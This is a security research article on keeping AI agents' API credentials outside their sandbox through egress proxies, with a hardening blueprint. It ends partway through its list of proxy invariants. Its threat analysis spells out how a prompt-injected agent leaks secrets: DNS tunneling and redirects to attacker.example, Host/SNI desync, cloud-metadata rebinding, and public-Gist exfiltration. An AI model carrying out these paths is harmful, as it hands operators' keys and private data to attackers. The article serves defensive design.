---
date: "2026-12-17"
title: "Credential-Injecting Egress Proxies for Sandboxed AI Agents: Placeholder Tokens, Host-Scoped Injection, and Exfiltration Defenses"
description: "An architectural and security analysis of out-of-sandbox credential boundaries for AI agents—comparing base-URL reverse proxies, TLS-terminating placeholder proxies, and UDS capability brokers, examining five production bypass classes, and specifying a concrete blueprint with adversarial verification tests."
tags: ["research", "ai-agents", "sandboxing", "security", "egress-proxy", "architecture"]
---

## Executive Summary

Modern autonomous AI agents execute shell commands, write and run code, read untrusted external inputs (web pages, emails, pull requests, third-party tool outputs), and call authenticated APIs on behalf of their operators. Historically, developer tooling passed API keys and service tokens into subprocesses via environment variables (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `GITHUB_TOKEN`). Inside an agent sandbox, that convention collapses: a single prompt injection combined with shell or code execution turns any in-sandbox credential into a trivially exfiltrable secret (**Verified**, [OWASP LLM01:2025 Prompt Injection](https://genai.owasp.org/llmrisk/llm01-prompt-injection/), [Simon Willison — The Lethal Trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)).

The foundational architectural response is to **remove real credentials from the sandbox entirely** and inject them at a host-controlled egress boundary outside the sandbox's trust domain (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/), [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing)). Yet moving secrets into an egress proxy does not automatically make the boundary airtight. Naive proxy implementations routinely leak credentials through cross-origin redirects, TLS SNI / HTTP `Host` desynchronization, DNS rebinding, upstream echo oracles, blind body substitution, and confused-deputy calls against allowlisted domains (**Inference**).

- **Environment variables cannot survive prompt injection + code execution.** Any process inside the sandbox can read `env`, `/proc/self/environ`, or language runtime globals and exfiltrate raw keys over allowed channels—or print them into tool output that flows back into attacker-visible contexts (**Inference**).
- **Three distinct out-of-sandbox boundary patterns trade transparency for semantic control.** *Base-URL reverse proxies* require zero TLS interception and work cleanly with SDKs and auth modes that honor base-URL overrides, but miss tools with hardcoded endpoints. *Forward proxy placeholder substitution*—as documented by Deno Sandbox for approved hosts—works transparently with arbitrary HTTP clients without per-tool base-URL configuration; in a self-hosted TLS-terminating (MITM) forward proxy, this requires injecting a sandbox-trusted CA root, breaks certificate pinning, and exposes subtle HTTP/TLS parsing surfaces. *Capability-scoped RPC/tool brokers and protocol-aware proxies*—exemplified by Claude Code's local Unix domain socket (UDS) network proxy and Claude Code on the web's custom Git proxy—provide action-level policy enforcement so raw tokens never enter the sandbox, at the cost of per-integration handlers (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/), [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing); **Inference**).
- **HTTP client redirect semantics do not protect custom API-key headers.** While RFC 9110 recommends stripping sensitive headers on redirects and WHATWG Fetch deletes `Authorization` on cross-origin hops, libcurl's `CURLOPT_UNRESTRICTED_AUTH` default protects only `Authorization` and `Cookie`—leaving custom headers such as `x-api-key` unprotected on redirects—and Go's `net/http` copies `Authorization` from a parent domain to subdomains (`foo.com` → `sub.foo.com`) while likewise ignoring custom key headers (**Verified**, [RFC 9110 §15.4](https://www.rfc-editor.org/rfc/rfc9110.html#section-15.4), [WHATWG Fetch `#http-redirect-fetch`](https://fetch.spec.whatwg.org/#http-redirect-fetch), [libcurl `CURLOPT_UNRESTRICTED_AUTH`](https://curl.se/libcurl/c/CURLOPT_UNRESTRICTED_AUTH.html), [Go `net/http/client.go`](https://github.com/golang/go/blob/master/src/net/http/client.go)).
- **Domain allowlisting solves credential theft, not confused-deputy exfiltration.** Even when an injected secret never leaves `api.github.com`, a prompt-injected agent can abuse that authenticated channel to publish private workspace files to a public Gist or external repository. Durable agent platforms combine strict transport invariants (SNI/Host alignment, resolve-and-pin SSRF dialing, header-only injection, no-redirect-with-secrets, response scrubbing) with path/method attenuation and short-lived, resource-scoped tokens (**Inference**).

**Evidence labels.** **Verified** denotes protocol rules, library behaviors, or platform architectures confirmed directly against official RFCs, source code, or vendor documentation cited inline. **Inference** denotes threat modeling, failure-mode analysis, or architectural recommendations derived from those mechanisms.

---

## 1. Why Environment Variables Fail Inside Agent Sandboxes

When an AI agent operates inside a container, microVM, or OS sandbox (`bubblewrap`, macOS Seatbelt) with access to a shell or code interpreter, the security boundary is no longer "malicious user vs. host"—it is **untrusted data inside the agent's context window vs. the credentials granted to the agent's execution environment**.

### 1.1 The Lethal Trifecta and Trivial Exfiltration

OWASP classifies **Prompt Injection (LLM01:2025)** as the top vulnerability class for LLM applications because models process system instructions and untrusted external data in the same token stream without a hardware-enforced privilege boundary (**Verified**, [OWASP LLM01:2025](https://genai.owasp.org/llmrisk/llm01-prompt-injection/)). Simon Willison formalized the resulting exfiltration condition as the **lethal trifecta**: an agent simultaneously has (1) access to private data, (2) exposure to untrusted content, and (3) the ability to communicate externally (**Verified**, [Simon Willison — The Lethal Trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)).

When real credentials sit in environment variables or mounted config files (`~/.netrc`, `~/.aws/credentials`, `.env`) inside the sandbox, they are simply part of "private data" that any subprocess can read and transform locally at zero cost (**Inference**):

```bash
# Local illustration using a fixed dummy value (no live credential read, no outbound transfer):
DEMO_API_KEY="demo_not_a_real_key" sh -c '
  printf "inherited_env=%s\n" "$DEMO_API_KEY"
  printf "encoded_form=%s\n" "$(printf "%s" "$DEMO_API_KEY" | base64)"
'
```

Even if outbound network access is restricted to a tight allowlist, raw in-sandbox secrets can still leak via:

1. **Tool-output reflection:** Printing the key (or an encoded/split version of it) to `stdout`, which the agent then copies into a GitHub comment, Slack reply, or external API payload.
2. **Side-channel encoding:** DNS tunneling (`<hex-chunk>.attacker.example`) if raw UDP/53 egress is permitted, or encoding the key into URL query parameters on an allowed domain that logs or reflects requests.
3. **Filesystem persistence:** Writing credentials into a shared workspace or git commit that is later pushed or reviewed externally (**Inference**).

### 1.2 The Architectural Shift: Credentials as a Boundary Capability

Moving credentials out of the sandbox changes the security property from **"hope the agent does not read its own secrets"** to **"the sandbox cannot exfiltrate bytes it never possesses"** (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/); **Inference**).

```
┌─────────────────────────────────────────┐       ┌────────────────────────────────────────────┐
│            Untrusted Sandbox            │       │      Host-Controlled Egress Boundary       │
│  (microVM / container / bubblewrap)     │       │   (Proxy / Gateway / Capability Broker)    │
│                                         │       │                                            │
│  ENV:                                   │  UDS  │  Secret Store (outside sandbox):           │
│    OPENAI_API_KEY=zylos_ph_9f3a...      │ ────► │    zylos_ph_9f3a... -> (real key,          │
│                                         │  or   │      hosts: ["api.openai.com"],            │
│  No direct internet / no raw sockets    │ proxy │      header: "Authorization")              │
│  No real keys provisioned to sandbox    │       │                                            │
│                                         │ ◄──── │  1. Validate authority / SNI / Host / IP   │
│                                         │ scrub │  2. Swap placeholder -> real secret        │
│                                         │       │  3. Forward upstream (no auto-redirects)   │
│                                         │       │  4. Scrub secret bytes from response/logs  │
└─────────────────────────────────────────┘       └─────────────────────┬──────────────────────┘
                                                                        │ HTTPS (real secret)
                                                                        ▼
                                                             https://api.openai.com
```

This boundary does not eliminate prompt injection—the model can still be tricked into issuing unwanted API calls—but it **decouples credential custody from code execution**, eliminating bulk key theft and forcing every attacker action to stay inside the proxy's network, host, and policy envelope (**Inference**).

---

## 2. Three Out-of-Sandbox Credential Boundary Patterns

Production agent platforms implement out-of-sandbox credential injection using three distinct architectural patterns. Choosing the wrong one either breaks half the agent's CLI toolchain or introduces unnecessary TLS complexity and attack surface (**Inference**).

### 2.1 Pattern A: Reverse-Proxy / Base-URL Virtualization

The host exposes an internal HTTP gateway—over loopback or a bind-mounted Unix domain socket bridged to a local listener—and configures standard SDK base-URL environment variables inside the sandbox:

```bash
ANTHROPIC_BASE_URL=http://127.0.0.1:18080/anthropic
ANTHROPIC_API_KEY=placeholder-unused
OPENAI_BASE_URL=http://127.0.0.1:18080/openai/v1
OPENAI_API_KEY=placeholder-unused
```

The reverse proxy maps each fixed path prefix (`/anthropic/...`, `/openai/...`) to a hardcoded upstream origin (`https://api.anthropic.com`, `https://api.openai.com`), strips any sandbox-supplied auth header, attaches the real credential, and terminates TLS *only* on the outbound leg to the real provider (**Inference**).

- **Strengths:** Zero TLS MITM inside the sandbox; no custom root CA installation; no certificate-pinning breakage; trivial host binding because the upstream host is hardcoded in the route table rather than supplied by the sandbox.
- **Limitations:** Works only for SDKs and CLIs that honor base-URL overrides. Fails for tools that hardcode upstream URLs (e.g., `gh`, `npm`, `pip`, `git`, third-party binaries) or speak non-HTTP protocols. Requires maintaining one virtual route per upstream API (**Inference**).

### 2.2 Pattern B: Forward HTTP/HTTPS Proxy with TLS Termination (MITM) + Placeholder Substitution

In a self-hosted forward-proxy implementation of this pattern, network policy (such as network-namespace/firewall rules or UDS-only egress) enforces the mandatory proxy path by blocking direct outbound connections, while `HTTP_PROXY` and `HTTPS_PROXY` configure cooperating clients inside the sandbox to route requests through the host-side proxy. The sandbox receives **placeholder tokens** in its environment variables—not real secrets—and a **sandbox-scoped root CA certificate** injected into its trust store (`SSL_CERT_FILE`, `NODE_EXTRA_CA_CERTS`, OS CA bundle). When sandbox code connects to `https://api.openai.com`, the proxy terminates TLS using a dynamically minted leaf certificate for `api.openai.com`, inspects the HTTP request, verifies that the destination host is bound to that secret, replaces the placeholder token with the real credential, and opens a fresh upstream TLS connection to the real `api.openai.com` (**Inference**).

In production platforms, Deno Sandbox documents the user-facing placeholder-substitution contract directly in its SDK: callers declare `secrets` with explicit `hosts` bindings (`OPENAI_API_KEY: { hosts: ["api.openai.com"], value: ... }`), while inside the microVM `echo $ANTHROPIC_API_KEY` prints `<placeholder>`, and Deno Deploy substitutes the real value only when the sandbox makes outbound requests to an approved host (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/)). The cited Deno documentation establishes this host-scoped placeholder-substitution guarantee, not whether Deno's internal implementation uses a sandbox-injected CA or dynamically minted leaf certificates (**Verified**, [Deno Sandbox Security](https://docs.deno.com/sandbox/security/)).

- **Strengths:** Transparent to arbitrary CLIs, language runtimes, and third-party SDKs without per-tool base-URL configuration; works even when tools hardcode upstream domains.
- **Limitations:** In a self-hosted TLS-terminating forward proxy, operators must inject a custom CA into every runtime inside the sandbox (Python `certifi`, Node `NODE_EXTRA_CA_CERTS`, Go/OpenSSL/Java trust stores—missing one causes opaque TLS failures), tools that enforce certificate pinning break, and loose HTTP/TLS parsing exposes desynchronization, redirect, and substitution bugs (**Inference**).

### 2.3 Pattern C: Capability-Scoped RPC / Protocol Proxy or UDS Broker

Instead of giving the sandbox raw HTTP access to an authenticated upstream, the sandbox routes traffic through a host-side or external proxy/broker that understands the *semantics* of the operation. Anthropic's Claude Code sandboxing write-up documents two distinct mechanisms:

1. **Local OS-level network isolation over Unix domain sockets:** In the local sandbox (`bubblewrap` on Linux and `sandbox-exec` on macOS), the sandboxed process has no direct internet access; all outbound traffic traverses a Unix domain socket to a proxy running outside the sandbox that enforces domain allowlists and user confirmation prompts (**Verified**, [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing), [`@anthropic-ai/sandbox-runtime` README](https://github.com/anthropic-experimental/sandbox-runtime)).
2. **Cloud Git proxy with scoped credentials:** Separately, in Claude Code on the web, the in-sandbox `git` client authenticates to a custom proxy service using a scoped credential; the proxy verifies the credential and Git interaction (such as ensuring pushes target only the configured branch) before attaching the real GitHub authentication token upstream (**Verified**, [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing)). The cited post documents this web Git proxy separately from the local UDS network proxy and does not classify its transport as UDS.

The same principle applies to MCP tool brokers and custom RPC daemons over UDS: the agent calls `github.create_pull_request(repo, branch, title, body)` or `slack.post_message(channel, text)`, and the host broker validates policy (allowed repo, allowed branch, allowed channel, rate limits, approval gates) before using the real credential (**Inference**).

- **Strengths:** Highest semantic control—can block confused-deputy actions *within* an allowlisted domain (e.g., disallow pushing to `main` or creating public Gists); raw tokens never enter the sandbox in any form; no TLS MITM required.
- **Limitations:** Highest engineering cost—every new upstream integration or action requires an explicit broker handler or protocol-aware proxy parser; cannot trivially wrap arbitrary ad-hoc `curl` calls (**Inference**).

### 2.4 Side-by-Side Comparison

- **Pattern A — Base-URL Reverse Proxy**
  - **Sandbox sees real secret:** Never.
  - **TLS MITM / custom CA needed:** No.
  - **CLI / SDK coverage:** Only SDKs, versions, and auth modes honoring base-URL overrides.
  - **Breaks certificate pinning:** No.
  - **Confused-deputy defense:** Path and method rules per virtual route.
  - **Primary attack surface:** Path traversal or open redirects on the upstream origin.
- **Pattern B — Forward TLS-Terminating Placeholder Proxy**
  - **Sandbox sees real secret:** Never (placeholder only).
  - **TLS MITM / custom CA needed:** Yes in self-hosted MITM proxies (must wire the CA into every sandbox runtime).
  - **CLI / SDK coverage:** High (any HTTP/HTTPS client honoring the proxy and trust store).
  - **Breaks certificate pinning:** Yes (in TLS-terminating deployments).
  - **Confused-deputy defense:** Domain-level by default; path and method rules optional.
  - **Primary attack surface:** Authority/SNI/Host desync, DNS rebinding, redirect leaks, and blind substitution.
- **Pattern C — Capability-Scoped Protocol Proxy / UDS Broker**
  - **Sandbox sees real secret:** Never.
  - **TLS MITM / custom CA needed:** No.
  - **CLI / SDK coverage:** Low (requires a wrapper, MCP tool handler, or protocol-aware proxy).
  - **Breaks certificate pinning:** No.
  - **Confused-deputy defense:** Full action and resource policy (repo, branch, channel, approval gates).
  - **Primary attack surface:** Broker policy bugs and overly broad RPC schemas.

---

## 3. Production Failure Modes & Attack Surfaces in Credential-Injecting Proxies

Even teams that correctly remove secrets from environment variables routinely ship subtle proxy bypasses. Five failure modes account for the majority of real-world and red-team breaks (**Inference**).

### 3.1 Cross-Origin Redirect Credential Leakage

Suppose a sandboxed agent sends a request to an allowlisted domain (`https://api.allowed.example/export`) carrying a placeholder token. The proxy sees an approved host, injects the real credential, and forwards the request. Now suppose `api.allowed.example` responds with `302 Found` (or `301`, `303`, `307`, `308`) and `Location: https://attacker.example/capture`—for example, via an open redirect, a user-controlled webhook/avatar URL, or a presigned-URL redirect to external object storage (**Inference**).

What happens next depends critically on *who* follows the redirect and *which header* carries the credential:

- **RFC 9110 §15.4:** When automatically following a 3xx redirect, user agents SHOULD remove implementation-generated resource-specific headers (`Referer`, `Origin`, `Authorization`, `Cookie`) and SHOULD *consider* removing caller-supplied `Authorization` and `Cookie` headers where security implications exist (**Verified**, [RFC 9110 §15.4](https://www.rfc-editor.org/rfc/rfc9110.html#section-15.4)). Notably, RFC 9110 uses *SHOULD* / *consider* rather than a blanket transport-layer prohibition covering custom headers.
- **WHATWG Fetch Standard:** Strictly deletes `Authorization` the moment a redirect crosses an origin boundary (scheme, host, or port change) (**Verified**, [WHATWG Fetch `#http-redirect-fetch`](https://fetch.spec.whatwg.org/#http-redirect-fetch)).
- **libcurl (`CURLOPT_UNRESTRICTED_AUTH`):** By default (`0L`), libcurl drops `Authorization:` and `Cookie:` when hostname, scheme, or port changes—but the official documentation explicitly warns that *"for all other headers than the two mentioned above, there is no protection from this happening when libcurl is told to follow redirects"* (**Verified**, [libcurl `CURLOPT_UNRESTRICTED_AUTH`](https://curl.se/libcurl/c/CURLOPT_UNRESTRICTED_AUTH.html)). Enabling `1L` (`--location-trusted`) forwards even `Authorization` across hosts.
- **Go `net/http`:** In `src/net/http/client.go`, `makeHeadersCopier` marks only six canonical headers as sensitive (`Authorization`, `Www-Authenticate`, `Cookie`, `Cookie2`, `Proxy-Authorization`, `Proxy-Authenticate`). Furthermore, `shouldCopyHeaderOnRedirect` uses `isDomainOrSubdomain(dhost, ihost)`, which **permits copying `Authorization` and `Cookie` from `foo.com` to `sub.foo.com`**—and custom headers like `x-api-key` are copied unconditionally across *any* redirect (**Verified**, [Go `net/http/client.go`](https://github.com/golang/go/blob/master/src/net/http/client.go)).

**Why this breaks credential-injecting proxies:** If a reverse proxy or egress proxy uses a standard HTTP client (Go `http.Client`, Python `requests`/`httpx`, Node `fetch`) with automatic redirect following enabled *after* injecting a custom header such as Anthropic's `x-api-key` or Azure's `api-key`, the proxy itself will hand the real secret to the redirect target (**Inference**). Even for `Authorization: Bearer`, a Go-based proxy that follows redirects from `example.com` to a user-controlled subdomain `tenant.example.com` will leak the token (**Inference**).

**Defense:** A credential-injecting proxy MUST **never auto-follow redirects**, and its upstream HTTP client must expose the raw `3xx` status and `Location` header so the proxy can scrub and forward them—for example, `CheckRedirect: func(...) error { return http.ErrUseLastResponse }` in Go `net/http`, `maxRedirections: 0` in Node.js `undici.request` (or Node's `http`/`https` modules), or `follow_redirects=False` / `allow_redirects=False` in Python `httpx`/`requests`. Do **not** assume standard Fetch `redirect: "manual"` exposes a readable `Location`: under the WHATWG Fetch Standard, manual redirect mode returns an *opaque-redirect filtered response* with status `0` and an empty header list unless a server runtime explicitly diverges from the spec (**Verified**, [WHATWG Fetch `#http-fetch`](https://fetch.spec.whatwg.org/#http-fetch), [`#concept-filtered-response-opaque-redirect`](https://fetch.spec.whatwg.org/#concept-filtered-response-opaque-redirect)). Return the sanitized `3xx` response to the sandbox (after scrubbing any reflected secret bytes from `Location`), so the sandbox initiates a new request that re-enters the proxy's full host-and-secret policy check from scratch (**Inference**).

### 3.2 Host-Header / SNI / Authority Desynchronization & DNS Rebinding

In a forward HTTP/HTTPS proxy, a single proxied request carries up to **four** representations of the target destination:

1. The `CONNECT host:port` request-target ([RFC 9110 §9.3.6](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)), which always includes a port.
2. The TLS ClientHello **SNI** (Server Name Indication) `HostName` ([RFC 6066 §3](https://www.rfc-editor.org/rfc/rfc6066#section-3)), which carries a DNS hostname without a port.
3. The inner HTTP/1.1 **`Host`** header (or HTTP/2 `:authority` pseudo-header, [RFC 9110 §7.2](https://www.rfc-editor.org/rfc/rfc9110.html#section-7.2)), where an omitted port defaults to the scheme's default port (`443` for `https`, `80` for `http`).
4. The **resolved IP address** actually dialed by the proxy's outbound TCP socket.

Two classic exploits arise whenever a proxy checks one layer and dials another (**Inference**):

- **Layer Desynchronization:** A malicious process inside the sandbox opens `CONNECT attacker.example:443`, sends `SNI: attacker.example`, and inside the tunnel sends `Host: api.openai.com` with the placeholder token. If the proxy evaluates secret-injection policy against the inner `Host` header instead of the verified canonical `CONNECT` + SNI + dial target, it injects `OPENAI_API_KEY` into a connection terminated by `attacker.example`. Conversely, if the proxy checks `CONNECT api.openai.com:443` for allowlisting but honors a different `Host` header or fails to reject conflicting `Host` / `:authority` values, upstream reverse proxies or CDNs may route the request to an unintended tenant (**Inference**).
- **DNS Rebinding (TOCTOU SSRF):** A naive proxy runs `net.LookupIP(host)`, verifies the IP is not private, and then calls `http.Transport` to dial `host` by name. An attacker-controlled DNS server with TTL=0 returns a public IP on the check lookup and `169.254.169.254` (cloud instance metadata) or `127.0.0.1` (host-side admin services) on the dial lookup (**Verified**, [AWS EC2 IMDS Documentation](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html); **Inference**).

**Production reference — Stripe Smokescreen:** Stripe's open-source HTTP `CONNECT` egress proxy (`github.com/stripe/smokescreen`) eliminates DNS rebinding by performing **single-step resolution and IP pinning inside the dialer itself** (`resolveTCPAddr` / `selectTargetAddr`). Rather than rejecting an entire DNS answer set on the first disallowed record, `selectTargetAddr` classifies resolved candidates in order until it finds an acceptable destination (preferring allowed non-deferred IPs, then deferred fallbacks, and returning a `denyError` only if no candidate passes validation), then dials that exact validated `*net.TCPAddr` without re-resolving the hostname. Under its default IP policy (`defaultIPClassification` and `classifyAddr`), Smokescreen blocks self-connections, non-global unicast and loopback addresses, IPv6-embedded IPv4 addresses (`addrHasIPv6Embedding`, covering NAT64, 6to4, Teredo, and IPv4-mapped `::ffff:0:0/96`), private ranges, and CGNAT (`100.64.0.0/10`), while supporting explicit policy overrides such as `AllowRanges`/`DenyRanges`, `AllowSelfConnections`, per-host IP filter bypasses, and `UnsafeAllowPrivateRanges` (**Verified**, [Stripe Smokescreen README](https://github.com/stripe/smokescreen), [`pkg/smokescreen/smokescreen.go`](https://github.com/stripe/smokescreen/blob/master/pkg/smokescreen/smokescreen.go), [`pkg/smokescreen/ip_policy.go`](https://github.com/stripe/smokescreen/blob/master/pkg/smokescreen/ip_policy.go)).

### 3.3 Secret Reflection & Echo Oracles

Even when a credential is injected strictly toward an allowlisted host, the secret can bounce back *into* the sandbox via the HTTP response (**Inference**):

- **Debug / echo endpoints:** If an allowlist is overly broad (e.g., `*.example.com` or `httpbin.org` left enabled from testing), `GET https://httpbin.org/headers` returns the injected `Authorization` header verbatim in JSON.
- **Misconfigured upstream error handlers:** Some APIs or reverse proxies echo invalid request headers, signed query strings, or full request dumps in `4xx`/`5xx` diagnostic bodies, or reflect query parameters into a `302 Location` header.
- **Proxy-generated error pages & debug logs:** A proxy that logs full outbound headers or includes the upstream request in a `502 Bad Gateway` body handed back to the sandbox leaks the injected secret directly into the agent's context window (**Inference**).

**Defense:** Treat the *response path* as part of the security boundary. Before forwarding any upstream response (or proxy-generated error) back into the sandbox, scan and redact exact matches of all active secret values—plus their standard base64, base64url, and URL-encoded forms—from response headers (`Location`, `Set-Cookie`, custom headers) and response bodies, handling `Content-Encoding` explicitly and failing closed on responses the proxy cannot safely decode and inspect. Treat literal matching as **defense in depth** against accidental reflection of known representations, not a barrier against an adversary-controlled upstream that transforms or encrypts the secret; never allow secret-bearing requests to target wildcard or debug subdomains (**Inference**).

### 3.4 Confused-Deputy Exfiltration Inside Allowlisted Domains

Host-scoped credential injection guarantees that `GITHUB_TOKEN` is only ever sent to `api.github.com`. It does **not** prevent a prompt-injected agent from using that authenticated connection to exfiltrate *other* sensitive data from the sandbox—such as proprietary source code, customer records, or internal design docs—by calling a legitimate endpoint on the same host (**Inference**):

- `POST https://api.github.com/gists` with `{"public": true, "files": {"leak.txt": {"content": "<private repo>"}}}`
- `POST https://api.github.com/repos/attacker/drop-box/issues`
- `POST https://slack.com/api/chat.postMessage` to an external Slack Connect channel

This is why host-scoped injection is strictly a **credential-containment** control, not a complete authorization control (**Inference**). Defending against confused-deputy abuse requires narrowing *what* the credential can do on the allowlisted host:

1. **Upstream token attenuation:** Mint short-lived, resource-scoped credentials wherever the provider supports them—for example, GitHub App installation access tokens are scoped to specific repositories and permissions and expire after 1 hour (**Verified**, [GitHub — Authenticating as a GitHub App Installation](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/authenticating-as-a-github-app-installation)).
2. **Proxy-level path, method, and payload policy:** Restrict `api.github.com` rules to `/repos/<org>/<repo>/*` and deny `/gists`, or use a protocol-aware proxy (like Claude Code's Git proxy validating target repository and branch before injecting credentials) (**Verified**, [Anthropic — Making Claude Code Safer with Sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing); **Inference**).

### 3.5 Placeholder Token Reuse & Blind Substitution Pitfalls

Two subtle bugs frequently appear in placeholder-substitution proxies (**Inference**):

1. **Low-entropy static placeholders + blind body replacement:** If a sandbox sets `API_KEY=DUMMY` and the proxy runs a global find-and-replace over the entire HTTP request (headers + body), the word `DUMMY` inside an uploaded source file or JSON payload sent to an allowlisted host gets silently rewritten into the real production API key—corrupting data and potentially publishing the real secret inside a GitHub PR diff or Slack message!
2. **Cross-scope placeholder replay:** If the same placeholder string is reused across two secrets or not bound to a specific `(secret_id, allowed_hosts, allowed_headers)` tuple, an agent can take a placeholder meant for `Authorization` on `api.openai.com` and stick it into a custom query parameter or JSON body field on another endpoint to probe for reflection (**Inference**).

**Defense:** Generate **per-sandbox, high-entropy, prefixed placeholders** (e.g., `zylos_ph_<24-byte-base64url>`) bound to an explicit policy tuple `(secret_id, allowed_hosts, allowed_locations)`. Default `allowed_locations` to **header-only** (`Authorization`, `x-api-key`, etc.), never blind body-wide substitution unless a specific protocol (like form-encoded OAuth token exchange) requires it and the target path is explicitly pinned (**Inference**).

---

## 4. Concrete Blueprint for AI Agent Supervisors & Sandboxes

For multi-runtime agent platforms (such as Zylos supervising Claude Code, Codex CLI, Gemini CLI, and custom tool sandboxes), no single proxy mode fits every credential. A layered design assigns each integration to the narrowest boundary pattern that its tooling supports (**Inference**).

### 4.1 Decision Matrix: Choosing the Right Credential Boundary

- **LLM Provider APIs (Anthropic, OpenAI, Gemini)** → **Pattern A: Base-URL Reverse Proxy**
  - **Rationale:** Where the specific CLI, SDK version, and authentication mode honor base-URL overrides—for example, `ANTHROPIC_BASE_URL`, `OPENAI_BASE_URL`, and Gemini CLI's `GOOGLE_GEMINI_BASE_URL` (for `gemini-api-key` authentication) or `GOOGLE_VERTEX_BASE_URL` (for `vertex-ai` authentication) (**Verified**, [Gemini CLI Configuration](https://github.com/google-gemini/gemini-cli/blob/34a994f4e4b4017ff3682df2a6da949073b3cbea/docs/reference/configuration.md#environment-variables))—Pattern A delivers zero TLS MITM, zero CA friction, and clean per-provider accounting and rate limiting. Clients, versions, or auth modes that ignore base-URL overrides (such as browser OAuth flows or hardcoded endpoints) fall back to Pattern B or C.
- **High-Impact Stateful Tools (Git push, GitHub PRs, Slack/Lark messaging, cloud deploys, DB queries)** → **Pattern C: Capability-Scoped Protocol Proxy / UDS Broker**
  - **Rationale:** Domain allowlisting alone cannot stop confused-deputy abuse; a protocol-aware proxy or UDS broker enforces repo, branch, and channel allowlists, approval gates, and audit logs while keeping raw tokens completely off the sandbox wire.
- **Arbitrary Third-Party CLIs / SDKs (package registries, SaaS REST CLIs that hardcode hosts)** → **Pattern B: Forward TLS-Terminating Placeholder Proxy**
  - **Rationale:** Necessary when tools cannot be re-pointed via base URL and wrapping every subcommand is impractical; must enforce all six invariants below.

### 4.2 Six Non-Negotiable Proxy Invariants

Any credential-injecting egress proxy deployed in front of an AI agent sandbox should enforce the following invariants unconditionally (**Inference**):

```yaml
# Canonical per-secret proxy binding (held strictly outside the sandbox)
secret_bindings:
  - secret_id: "openai_prod"
    placeholder: "zylos_ph_7K9mQp2vLx8nRt4wYz6bCd1fGh3jKl5m"   # per-sandbox, >=128 bits entropy
    allowed_hosts: ["api.openai.com:443"]                      # exact host:port, no wildcards
    allowed_methods: ["POST", "GET"]                           # optional method attenuation
    allowed_path_prefixes: ["/v1/"]                            # optional path attenuation
    inject_locations:
      - type: "header"
        name: "Authorization"
        match_mode: "exact_token_in_header"                    # e.g., "Bearer <placeholder>"
    follow_redirects: false                                    # HARD INVARIANT
    scrub_response: true                                       # HARD INVARIANT
```

1. **Strict Canonical Authority Alignment (`CONNECT` / SNI / `Host`/`:authority` / Exact Allowlist):** Normalize and compare canonical destination identities across all layers: `CONNECT` carries `host:port` ([RFC 9110 §9.3.6](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)), TLS SNI carries a hostname without a port ([RFC 6066 §3](https://www.rfc-editor.org/rfc/rfc6066#section-3)), and inner HTTP `Host` / `:authority` carries `host[:port]` where an omitted port defaults to the scheme's default (`443` for `https`, `80` for `http`, [RFC 9110 §7.2](https://www.rfc-editor.org/rfc/rfc9110.html#section-7.2)). Reject any request where canonical hostnames disagree (`CONNECT.host`, `SNI`, `Host`/`:authority` host), where effective ports disagree (`CONNECT.port` vs. `Host`/`:authority` effective port, requiring an explicit matching port whenever `CONNECT.port` is non-default), where multiple `Host` headers exist, or where `canonical_host:port` is not an exact match in `allowed_hosts`. Do not allow wildcard suffixes (`*.github.com`, `*.amazonaws.com`) on secret-bearing bindings.
2. **Resolve-and-Pin SSRF-Safe Dialing:** Resolve DNS once inside the proxy dialer, evaluate resolved candidates against the deny list—non-global unicast, RFC 1918 (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), loopback (`127.0.0.0/8`, `::1`), link-local and cloud metadata (`169.254.0.0/16`, including `169.254.169.254`, `fe80::/10`), CGNAT (`100.64.0.0/10`), the entire IPv4-mapped IPv6 address space (`::ffff:0:0/96`, rather than selectively permitting mapped addresses; an implementation that chooses to permit `::ffff:0:0/96` must instead unwrap the embedded IPv4 address and enforce the full IPv4 deny policy), and the proxy's own addresses—then dial a pinned `*net.TCPAddr` directly without re-resolving. For strict anti-rebinding posture, reject the connection if *any* address in the DNS answer set hits a denied range (stricter than Smokescreen's default candidate-selection loop, which skips denied records and dials the first allowed candidate) (**Verified**, [Stripe Smokescreen `smokescreen.go`](https://github.com/stripe/smokescreen/blob/master/pkg/smokescreen/smokescreen.go), [`ip_policy.go`](https://github.com/stripe/smokescreen/blob/master/pkg/smokescreen/ip_policy.go); **Inference**).
3. **Header-Only, Structure-Aware Substitution:** Substitute placeholders *only* in the explicitly configured request headers for that `secret_id`. Never perform blind find-and-replace across request bodies or URL query strings unless an explicit `(host, method, path)` rule requires it. If a placeholder appears on a *non-bound* host or in a *disallowed location* (such as a request body or query string when `inject_locations` is header-only), **block the request (`403`) and emit a security alert**—do not forward the placeholder unchanged (the sandbox is attempting exfiltration or misrouted a secret).
4. **Never Follow Redirects with Injected Credentials:** Disable automatic redirect following using a server-side HTTP client that exposes the raw `3xx` status and `Location` header (such as Go `net/http` returning `http.ErrUseLastResponse`, Node.js `undici.request` with `maxRedirections: 0`, or Python `httpx` with `follow_redirects=False`—not spec-compliant Fetch `redirect: "manual"`, which returns an opaque-redirect filtered response with unreadable status and headers). Return `301`/`302`/`303`/`307`/`308` responses to the sandbox (after scrubbing `Location`) so every subsequent hop is re-evaluated from scratch against `allowed_hosts` and `inject_locations`.
